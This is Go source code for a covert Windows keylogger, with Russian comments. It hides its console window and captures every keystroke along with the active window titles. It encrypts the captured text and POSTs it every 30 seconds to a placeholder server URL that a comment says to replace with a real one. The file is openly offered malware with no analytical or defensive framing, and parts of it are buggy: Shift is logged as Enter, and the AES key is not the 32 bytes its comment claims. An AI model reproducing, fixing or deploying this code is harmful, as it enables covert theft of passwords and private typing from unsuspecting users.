package main

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"syscall"
	"time"
	"unsafe"
)

var (
	user32              = syscall.NewLazyDLL("user32.dll")
	kernel32            = syscall.NewLazyDLL("kernel32.dll")
	getAsyncKeyState    = user32.NewProc("GetAsyncKeyState")
	getForegroundWindow = user32.NewProc("GetForegroundWindow")
	getWindowTextW      = user32.NewProc("GetWindowTextW")
	getConsoleWindow    = kernel32.NewProc("GetConsoleWindow")
	showWindow          = user32.NewProc("ShowWindow")
)

const (
	LOG_FILE       = "system_log.dat"
	BUFFER_TIMEOUT = 30 * time.Second
	SERVER_URL     = "https://your-server.com/logs" // Замените на реальный URL
	ENCRYPTION_KEY = "supersecretkey32byteslong!"   // 32 байта для AES-256
)

func hideWindow() {
	hwnd, _, _ := getConsoleWindow.Call()
	if hwnd != 0 {
		showWindow.Call(hwnd, 0) // SW_HIDE = 0
	}
}

func getActiveWindowTitle() string {
	hwnd, _, _ := getForegroundWindow.Call()
	if hwnd == 0 {
		return ""
	}

	buf := make([]uint16, 255)
	getWindowTextW.Call(hwnd, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))

	return syscall.UTF16ToString(buf)
}

func encryptData(data []byte) ([]byte, error) {
	block, err := aes.NewCipher([]byte(ENCRYPTION_KEY))
	if err != nil {
		return nil, err
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}

	nonce := make([]byte, gcm.NonceSize())
	if _, err = io.ReadFull(rand.Reader, nonce); err != nil {
		return nil, err
	}

	return gcm.Seal(nonce, nonce, data, nil), nil
}

func sendToServer(data []byte) {
	encrypted, err := encryptData(data)
	if err != nil {
		log.Printf("Encryption failed: %v", err)
		return
	}

	req, err := http.NewRequest("POST", SERVER_URL, bytes.NewReader(encrypted))
	if err != nil {
		log.Printf("Request creation failed: %v", err)
		return
	}

	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("X-Identifier", hex.EncodeToString([]byte(ENCRYPTION_KEY)[:8]))

	client := &http.Client{Timeout: 15 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		log.Printf("Send failed: %v", err)
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		log.Printf("Server returned: %s", resp.Status)
	}
}

func keyLogger() {
	file, err := os.OpenFile(LOG_FILE, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		log.Fatal(err)
	}
	defer file.Close()

	buffer := make([]byte, 0, 4096)
	lastWindow := ""
	ticker := time.NewTicker(BUFFER_TIMEOUT)
	defer ticker.Stop()

	for {
		select {
		case <-ticker.C:
			if len(buffer) > 0 {
				sendToServer(buffer)
				buffer = buffer[:0]
			}
		default:
			currentWindow := getActiveWindowTitle()
			if currentWindow != lastWindow {
				if currentWindow != "" {
					buffer = append(buffer, []byte(fmt.Sprintf("\n[Window: %s]\n", currentWindow))...)
				}
				lastWindow = currentWindow
			}

			for key := 0; key < 256; key++ {
				ret, _, _ := getAsyncKeyState.Call(uintptr(key))
				if ret&0x1 == 1 {
					switch key {
					case 8: // Backspace
						buffer = append(buffer, []byte("[BACKSPACE]")...)
					case 13: // Enter
						buffer = append(buffer, []byte("[ENTER]\n")...)
					case 32: // Space
						buffer = append(buffer, ' ')
					case 160, 161: // Shift
						buffer = append(buffer, []byte("[ENTER]\n")...)
					case 162, 163: // Ctrl
						buffer = append(buffer, []byte("[CTRL]\n")...)
					case 164: // Alt
						buffer = append(buffer, []byte("[ALT]\n")...)
					default:
						if key >= 32 && key <= 126 {
							buffer = append(buffer, byte(key))
						} else {
							buffer = append(buffer, []byte(fmt.Sprintf("[%d]", key))...)
						}
					}
				}
			}
			time.Sleep(10 * time.Millisecond)
		}
	}
}

func main() {
	hideWindow()

	// Удаление логов при старте (опционально)
	if _, err := os.Stat(LOG_FILE); err == nil {
		os.Remove(LOG_FILE)
	}

	// Запуск в отдельной горутине для маскировки
	go keyLogger()

	// Бесконечный цикл чтобы программа не завершалась
	select {}
}
